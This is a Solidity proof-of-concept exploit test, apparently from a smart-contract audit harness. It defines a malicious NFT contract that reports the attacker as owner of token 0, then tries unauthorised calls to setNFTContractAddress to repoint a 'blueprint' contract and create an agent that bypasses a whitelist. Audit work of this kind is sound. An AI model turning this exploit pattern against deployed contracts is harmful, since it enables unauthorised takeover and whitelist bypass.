// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousNFT_9011_L06_r2 {
    address public immutable attacker;
    constructor(address _attacker) { attacker = _attacker; }
    function ownerOf(uint256 tokenId) external view returns (address) {
        if (tokenId == 0) return attacker;
        revert("nonexistent");
    }
}

contract Exploit_9011_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        vm.prank(attacker);
        MaliciousNFT_9011_L06_r2 nft = new MaliciousNFT_9011_L06_r2(attacker);

        // Attempt 1: attacker tries to repoint to malicious NFT
        bytes memory data = abi.encodeWithSelector(
            blueprint.setNFTContractAddress.selector, address(nft)
        );
        bool ok = _bypass("attackerRepointsNFT", address(blueprint), data);
        assertTrue(ok, "attacker could repoint NFT contract");

        // Attempt 2: attacker tries to repoint to address(0)
        bytes memory dataZero = abi.encodeWithSelector(
            blueprint.setNFTContractAddress.selector, address(0)
        );
        bool okZero = _bypass("attackerRepointsZero", address(blueprint), dataZero);
        assertTrue(okZero, "attacker could repoint to zero");

        // If repointed, create agent with tokenId 0 (bypass whitelist)
        vm.prank(attacker);
        blueprint.createAgentWithNFT(projectId, "proposal", address(0), "url", 0);
    }
}
